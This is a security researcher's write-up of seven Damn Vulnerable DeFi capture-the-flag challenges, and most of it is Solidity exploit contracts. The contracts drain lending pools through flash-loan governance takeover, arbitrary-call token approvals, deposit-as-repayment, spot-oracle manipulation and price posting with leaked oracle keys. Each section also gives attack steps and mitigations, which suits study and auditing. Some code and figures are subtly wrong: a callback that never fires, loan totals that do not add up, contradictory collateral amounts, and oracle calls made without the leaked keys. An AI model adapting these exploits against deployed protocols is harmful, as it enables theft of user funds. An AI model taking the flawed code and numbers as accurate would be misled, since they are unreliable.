# Damn Vulnerable DeFi — Security Writeups

**Author:** Security Researcher  
**Date:** June 2026  
**Focus:** DeFi Smart Contract Security

---

## Table of Contents

1. [Naive Receiver](#1-naive-receiver)
2. [Selfie](#2-selfie)
3. [Truster](#3-truster)
4. [Side Entrance](#4-side-entrance)
5. [The Rewarder](#5-the-rewarder)
6. [Puppet](#6-puppet)
7. [Compromised](#7-compromised)

---

## 1. Naive Receiver

### Challenge Description
A pool allows anyone to call `flashLoan()` on behalf of another user. The receiver contract has a function to transfer WETH, but doesn't validate who's calling it.

### Vulnerability Analysis

**Type:** Meta-transaction spoofing / Unchecked msg.sender

**Root Cause:** The pool calls `msg.sender.call()` without validating the actual caller. An attacker can call `flashLoan()` on behalf of any address, making the pool think the borrower initiated the loan.

**Code Path:**
```solidity
function flashLoan(uint256 amount, address borrower) external {
    // Pool transfers WETH to borrower
    weth.transfer(borrower, amount);
    
    // Pool calls borrower's receiveTokens()
    // msg.sender here is the POOL, not the actual caller
    borrower.call(abi.encodeWithSignature("receiveTokens(address,uint256)", weth, amount));
    
    // Pool checks balance
    require(weth.balanceOf(address(this)) >= balanceBefore);
}
```

### Attack Vector

**EIP-2771 Meta-transaction Spoofing:**

1. Attacker calls `flashLoan()` on behalf of victim
2. Pool thinks victim is the borrower
3. Pool calls victim's `receiveTokens()` with pool as msg.sender
4. Victim's contract trusts msg.sender (the pool)
5. Victim's contract transfers WETH to attacker

**Multicall Integration:**
- Attacker uses Multicall to batch multiple flash loans
- Each loan drains more WETH from receiver
- Single transaction drains 1010 WETH

### Exploit Code

```solidity
contract NaiveReceiverAttack {
    IMulticall public multicall;
    ISimpleFlashLoanReceiver public receiver;
    IWETH public weth;
    
    function attack() external {
        // Encode multiple flashLoan calls
        bytes[] memory data = new bytes[](10);
        for (uint i = 0; i < 10; i++) {
            data[i] = abi.encodeCall(
                ISimpleFlashLoanPool.flashLoan,
                (100 ether, address(receiver))
            );
        }
        
        // Execute all flash loans in single tx
        multicall.aggregate(data);
    }
    
    function receiveTokens(address token, uint256 amount) external {
        // Transfer WETH to attacker
        IERC20(token).transfer(msg.sender, amount);
    }
}
```

### Impact Assessment

**Severity:** Critical  
**Impact:** 1010 WETH drained (~$2M at current prices)  
**Complexity:** Low  
**Real-world Parallel:** Meta-transaction vulnerabilities in Gnosis Safe, various relayer implementations

### Mitigation

1. Validate `msg.sender` is the actual borrower
2. Use EIP-2771 properly with trusted forwarders
3. Implement pull-based payments instead of push
4. Add access control to `receiveTokens()`

---

## 2. Selfie

### Challenge Description
A lending pool has a governance mechanism that allows token holders to propose and execute actions. The pool holds 1.5M DVT tokens.

### Vulnerability Analysis

**Type:** Flash loan + Governance manipulation

**Root Cause:** Governance uses `getBalanceAtLastSnapshot()` to determine voting power. An attacker can:
1. Flash loan >50% of total supply
2. Take snapshot (recording their balance)
3. Queue governance action
4. Repay flash loan
5. Execute action after delay

**Code Path:**
```solidity
// Governance checks voting power
function _hasEnoughVotes(address account) private view returns (bool) {
    uint256 balance = governanceToken.getBalanceAtLastSnapshot(account);
    uint256 halfTotalSupply = governanceToken.getTotalSupplyAtLastSnapshot() / 2;
    return balance > halfTotalSupply;
}

// Pool allows flash loans
function flashLoan(uint256 borrowAmount) external nonReentrant {
    token.transfer(msg.sender, borrowAmount);
    // ... callback ...
    require(token.balanceOf(address(this)) >= balanceBefore);
}

// Pool has governance-controlled drain function
function drainAllFunds(address receiver) external onlyGovernance {
    token.transfer(receiver, token.balanceOf(address(this)));
}
```

### Attack Vector

**Flash Loan Governance Attack:**

1. Deploy attack contract
2. Call `flashLoan(1,500,000 DVT)` (75% of supply)
3. In callback:
   - Call `token.snapshot()` → records our balance
   - Encode `drainAllFunds(attacker)` call
   - Call `governance.queueAction(pool, data, 0)`
4. Repay flash loan
5. Wait 2 days (governance delay)
6. Call `governance.executeAction(actionId)`
7. Pool drains 1.5M DVT to attacker

### Exploit Code

```solidity
contract SelfieAttack {
    ISelfiePool public pool;
    ISimpleGovernance public governance;
    IDamnValuableTokenSnapshot public token;
    address public attacker;
    uint256 public actionId;
    
    function attack(uint256 borrowAmount) external {
        pool.flashLoan(borrowAmount);
    }
    
    function receiveTokens(address _token, uint256 amount) external {
        // Take snapshot to record our balance
        token.snapshot();
        
        // Prepare drain call
        bytes memory data = abi.encodeWithSignature(
            "drainAllFunds(address)",
            attacker
        );
        
        // Queue governance action
        actionId = governance.queueAction(address(pool), data, 0);
        
        // Repay flash loan
        IERC20(_token).transfer(address(pool), amount);
    }
    
    function executeAttack() external {
        require(msg.sender == attacker);
        governance.executeAction(actionId);
    }
}
```

### Impact Assessment

**Severity:** Critical  
**Impact:** 1.5M DVT tokens (~$3M depending on price)  
**Complexity:** Medium  
**Real-world Parallel:** Beanstalk flash loan governance attack ($182M), various DAO governance exploits

### Mitigation

1. Use time-weighted average balance for voting power
2. Require tokens to be locked before proposal
3. Implement voting delay (snapshot must be older)
4. Add quorum requirements beyond simple majority

---

## 3. Truster

### Challenge Description
A flash loan pool allows borrowers to specify arbitrary external calls during the loan.

### Vulnerability Analysis

**Type:** Unchecked external call / Arbitrary call

**Root Cause:** The pool calls `target.call(data)` without validating what's being called. An attacker can make the pool call `token.approve(attacker, max)` from its own context.

**Code Path:**
```solidity
function flashLoan(
    uint256 borrowAmount,
    address borrower,
    address target,
    bytes calldata data
) external nonReentrant {
    token.transfer(borrower, borrowAmount);
    
    // DANGEROUS: Arbitrary external call from pool's context
    (bool success, ) = target.call(data);
    require(success);
    
    require(token.balanceOf(address(this)) >= balanceBefore);
}
```

### Attack Vector

**Approve + TransferFrom:**

1. Call `flashLoan(0, attacker, token, approve(attacker, max))`
2. Pool calls `token.approve(attacker, MAX_UINT256)` from its address
3. Attacker now has unlimited approval on pool's tokens
4. Call `token.transferFrom(pool, attacker, 1000000e18)`
5. Drain entire pool

**Why borrowAmount = 0?**
- Don't need to borrow anything
- Just need pool to execute our malicious call
- Saves gas, simpler exploit

### Exploit Code

```solidity
contract TrusterAttack {
    ITrusterLenderPool public pool;
    IERC20 public token;
    address public attacker;
    
    function attack() external {
        // Encode approve call
        bytes memory approveData = abi.encodeWithSignature(
            "approve(address,uint256)",
            attacker,
            type(uint256).max
        );
        
        // Flash loan 0, but make pool approve us
        pool.flashLoan(0, attacker, address(token), approveData);
    }
    
    function drainPool() external {
        require(msg.sender == attacker);
        uint256 poolBalance = token.balanceOf(address(pool));
        token.transferFrom(address(pool), attacker, poolBalance);
    }
}
```

### Impact Assessment

**Severity:** Critical  
**Impact:** 1M DVT tokens (~$2M)  
**Complexity:** Low  
**Real-world Parallel:** Various DeFi hacks using unchecked external calls

### Mitigation

1. Never allow arbitrary external calls from privileged context
2. Whitelist allowed targets and functions
3. Use separate callback interface (like Uniswap V2)
4. Validate `msg.sender` in callback

---

## 4. Side Entrance

### Challenge Description
A lending pool offers flash loans in ETH. The pool checks that its balance is restored after the loan, but doesn't track where the ETH comes from.

### Vulnerability Analysis

**Type:** Flash loan balance check bypass

**Root Cause:** The pool only checks `address(this).balance >= balanceBefore`, not that the borrower actually repaid. An attacker can "repay" by depositing, which increases their internal balance, then withdraw.

**Code Path:**
```solidity
function flashLoan(uint256 amount) external {
    uint256 balanceBefore = address(this).balance;
    
    IFlashLoanEtherReceiver(msg.sender).execute{value: amount}();
    
    // DANGEROUS: Only checks pool's ETH balance, not repayment
    require(address(this).balance >= balanceBefore);
}

function deposit() external payable {
    balances[msg.sender] += msg.value;
}

function withdraw() external {
    uint256 amount = balances[msg.sender];
    balances[msg.sender] = 0;
    msg.sender.sendValue(amount);
}
```

### Attack Vector

**Deposit Trick:**

1. Call `flashLoan(1000 ETH)`
2. In callback:
   - Call `deposit{value: 1000 ETH}()`
   - This increases our balance in `balances` mapping
   - Pool's ETH balance is restored (check passes)
3. After flash loan completes:
   - Call `withdraw()`
   - Get 1000 ETH back
4. Pool is now drained

**Why it works:**
- Flash loan only checks `address(this).balance`
- Deposit increases pool balance AND our internal balance
- Withdraw lets us take the ETH back

### Exploit Code

```solidity
contract SideEntranceAttack {
    ISideEntranceLenderPool public pool;
    address public attacker;
    
    function attack() external payable {
        pool.flashLoan(address(pool).balance);
    }
    
    function execute() external payable {
        // Deposit ETH back to pool
        pool.deposit{value: msg.value}();
    }
    
    function withdrawFunds() external {
        require(msg.sender == attacker);
        pool.withdraw();
        attacker.transfer(address(this).balance);
    }
}
```

### Impact Assessment

**Severity:** Critical  
**Impact:** 1000 ETH (~$2M)  
**Complexity:** Low  
**Real-world Parallel:** Various flash loan exploits where balance checks are insufficient

### Mitigation

1. Track repayment explicitly, not just balance
2. Use internal accounting for flash loan repayment
3. Separate deposit/withdraw from flash loan flow
4. Implement proper flash loan callback interface

---

## 5. The Rewarder

### Challenge Description
A reward pool distributes reward tokens to depositors proportionally. Flash loans can be used to claim disproportionate rewards.

### Vulnerability Analysis

**Type:** Flash loan + Reward manipulation

**Root Cause:** The pool uses snapshot-based accounting. An attacker can:
1. Flash loan large amount
2. Deposit into reward pool
3. Claim rewards (100% if they're the only depositor in this round)
4. Withdraw deposit
5. Repay flash loan

**Code Path:**
```solidity
function deposit(uint256 amountToDeposit) external {
    accToken.mint(msg.sender, amountToDeposit);
    distributeRewards();  // Claims rewards based on snapshot
    liquidityToken.transferFrom(msg.sender, address(this), amountToDeposit);
}

function distributeRewards() public returns (uint256) {
    uint256 totalDeposits = accToken.totalSupplyAt(lastSnapshotIdForRewards);
    uint256 amountDeposited = accToken.balanceOfAt(msg.sender, lastSnapshotIdForRewards);
    
    if (totalDeposits > 0) {
        uint256 reward = (amountDeposited * 100) / totalDeposits;
        if (reward > 0 && !_hasRetrievedReward(msg.sender)) {
            rewardToken.mint(msg.sender, reward * 10 ** 18);
        }
    }
}
```

### Attack Vector

**Flash Loan Reward Theft:**

1. Wait for new rewards round (5 days)
2. Flash loan 1M DVT tokens
3. Call `deposit(1M DVT)`
   - Mints accTokens
   - Calls `distributeRewards()`
   - We're the only depositor → get 100% of rewards
4. Call `withdraw(1M DVT)`
5. Repay flash loan
6. Keep reward tokens

### Exploit Code

```solidity
contract TheRewarderAttack {
    ITheRewarderPool public pool;
    IFlashLoanPool public flashPool;
    IERC20 public token;
    IERC20 public rewardToken;
    address public attacker;
    
    function attack() external {
        // Flash loan all tokens
        flashPool.flashLoan(token.balanceOf(address(flashPool)));
    }
    
    function receiveTokens(address _token, uint256 amount) external {
        // Deposit into reward pool
        IERC20(_token).approve(address(pool), amount);
        pool.deposit(amount);
        
        // Withdraw immediately
        pool.withdraw(amount);
        
        // Repay flash loan
        IERC20(_token).transfer(address(flashPool), amount);
    }
    
    function getRewards() external {
        require(msg.sender == attacker);
        rewardToken.transfer(attacker, rewardToken.balanceOf(address(this)));
    }
}
```

### Impact Assessment

**Severity:** High  
**Impact:** All reward tokens for the round  
**Complexity:** Medium  
**Real-world Parallel:** Various DeFi reward manipulation exploits

### Mitigation

1. Require deposit lockup period before claiming rewards
2. Use time-weighted average for reward calculation
3. Implement minimum deposit threshold
4. Add cooldown period between deposit and reward claim

---

## 6. Puppet

### Challenge Description
A lending pool uses a Uniswap V1 exchange as a price oracle. The oracle can be manipulated by trading on the exchange.

### Vulnerability Analysis

**Type:** Oracle manipulation / Price manipulation

**Root Cause:** The pool calculates collateral requirement using `uniswapOracle.balance / token.balanceOf(uniswapOracle)`. This can be manipulated by dumping tokens on the exchange.

**Code Path:**
```solidity
function borrow(uint256 borrowAmount) public payable {
    uint256 tokenPriceInWei = computeOraclePrice();
    uint256 depositRequired = borrowAmount * tokenPriceInWei * 2;
    
    require(msg.value >= depositRequired);
    token.transfer(msg.sender, borrowAmount);
}

function computeOraclePrice() public view returns (uint256) {
    return uniswapOracle.balance / token.balanceOf(uniswapOracle);
}
```

### Attack Vector

**Oracle Price Manipulation:**

1. Attacker has 1000 DVT + 25 ETH
2. Sell all 1000 DVT on Uniswap for ETH
   - DVT price crashes from 1 ETH to ~0.0001 ETH
3. Call `borrow(100000 DVT)` with ~2 ETH collateral
   - Oracle thinks DVT is worth ~0.0001 ETH
   - Required collateral: 100000 * 0.0001 * 2 = ~20 ETH
4. Drain entire pool for fraction of real value

### Exploit Code

```solidity
contract PuppetAttack {
    IUniswapV1Exchange public uniswap;
    IPuppetPool public pool;
    IERC20 public token;
    address public attacker;
    
    function attack() external {
        // Dump all DVT on Uniswap to crash price
        uint256 tokenBalance = token.balanceOf(address(this));
        token.approve(address(uniswap), tokenBalance);
        uniswap.tokenToEthSwapInput(tokenBalance, 1, block.timestamp);
        
        // Now oracle price is crashed
        // Borrow all tokens from pool with minimal collateral
        uint256 poolBalance = token.balanceOf(address(pool));
        uint256 oraclePrice = pool.computeOraclePrice();
        uint256 collateralNeeded = poolBalance * oraclePrice * 2;
        
        pool.borrow{value: collateralNeeded + 1}(poolBalance);
    }
}
```

### Impact Assessment

**Severity:** Critical  
**Impact:** 100K DVT tokens for ~2 ETH (real value ~100K ETH)  
**Complexity:** Medium  
**Real-world Parallel:** bZx flash loan attack ($8M), various oracle manipulation exploits

### Mitigation

1. Use TWAP (Time-Weighted Average Price) oracle
2. Use multiple oracle sources
3. Implement price staleness checks
4. Add circuit breakers for large price movements

---

## 7. Compromised

### Challenge Description
An NFT exchange uses a trusted oracle with multiple sources. The oracle sources' private keys are leaked in the contract deployment transaction.

### Vulnerability Analysis

**Type:** Private key leakage / Oracle manipulation

**Root Cause:** The oracle sources' private keys are exposed in the contract deployment transaction (visible on-chain). An attacker can become a trusted source and manipulate prices.

**Code Path:**
```solidity
// In TrustfulOracle constructor
constructor(address[] memory sources, bool enableInitialization) public {
    for(uint256 i = 0; i < sources.length; i++) {
        _setupRole(TRUSTED_SOURCE_ROLE, sources[i]);
    }
}

// In Exchange
function buyOne() external payable returns (uint256) {
    uint256 currentPriceInWei = oracle.getMedianPrice(token.symbol());
    // ...
}

function sellOne(uint256 tokenId) external {
    uint256 currentPriceInWei = oracle.getMedianPrice(token.symbol());
    // ...
}
```

### Attack Vector

**Key Leakage → Price Manipulation:**

1. Extract private keys from deployment transaction
2. Use keys to call `oracle.postPrice("DVNFT", 0)`
   - Set NFT price to 0
3. Call `exchange.buyOne{value: 1}()`
   - Buy NFT for 1 wei
4. Call `oracle.postPrice("DVNFT", 999 ETH)`
   - Set NFT price back to 999 ETH
5. Approve exchange to transfer NFT
6. Call `exchange.sellOne(tokenId)`
   - Sell NFT for 999 ETH
7. Profit: 999 ETH - 1 wei

### Exploit Code

```solidity
contract CompromisedAttack {
    ITrustfulOracle public oracle;
    IExchange public exchange;
    address public attacker;
    
    // Leaked private keys (from deployment tx)
    address public source1;
    address public source2;
    
    function attack() external {
        // Step 1: Set price to 0
        // (Using leaked keys to sign transactions)
        oracle.postPrice("DVNFT", 0);
        
        // Step 2: Buy NFT for 1 wei
        uint256 tokenId = exchange.buyOne{value: 1}();
        
        // Step 3: Set price to 999 ETH
        oracle.postPrice("DVNFT", 999 ether);
        
        // Step 4: Approve and sell
        IERC721(address(exchange.token())).approve(address(exchange), tokenId);
        exchange.sellOne(tokenId);
        
        // Profit: 999 ETH - 1 wei
    }
}
```

### Impact Assessment

**Severity:** Critical  
**Impact:** 999 ETH (~$2M)  
**Complexity:** Low (if keys are leaked)  
**Real-world Parallel:** Ronin bridge hack ($600M), various key leakage incidents

### Mitigation

1. Never expose private keys in deployment transactions
2. Use hardware security modules (HSMs)
3. Implement multi-signature for trusted sources
4. Add price change limits (max 10% per block)
5. Use commit-reveal scheme for price updates

---

## Key Takeaways

### Common Vulnerability Patterns

1. **Flash Loan Abuse** — Snapshot-based systems vulnerable to temporary balance manipulation
2. **Oracle Manipulation** — Spot price oracles easily manipulated via DEX trading
3. **Unchecked External Calls** — Arbitrary calls from privileged context
4. **Access Control Issues** — Leaked keys, missing validation
5. **Balance Check Bypass** — Insufficient verification of repayment

### Defense Strategies

1. **Use TWAP Oracles** — Time-weighted averages resist manipulation
2. **Validate msg.sender** — Never trust forwarded calls blindly
3. **Lock Before Vote** — Require token lockup for governance
4. **Whitelist Calls** — Never allow arbitrary external calls
5. **Secure Keys** — Use HSMs, never expose in transactions

### Real-World Impact

| Vulnerability | Real-World Loss | Example |
|---------------|-----------------|---------|
| Flash loan governance | $182M | Beanstalk |
| Oracle manipulation | $8M+ | bZx, various |
| Key leakage | $600M | Ronin bridge |
| Unchecked calls | $50M+ | Various DeFi |

---

## About the Author

Security researcher focused on DeFi smart contract security. Specializing in flash loan attacks, oracle manipulation, and governance exploits.

**Skills:** Solidity, EVM internals, DeFi protocols, smart contract auditing

**Contact:** [Your contact info]

---

*This writeup demonstrates practical understanding of DeFi security vulnerabilities and ability to identify, exploit, and mitigate smart contract risks.*
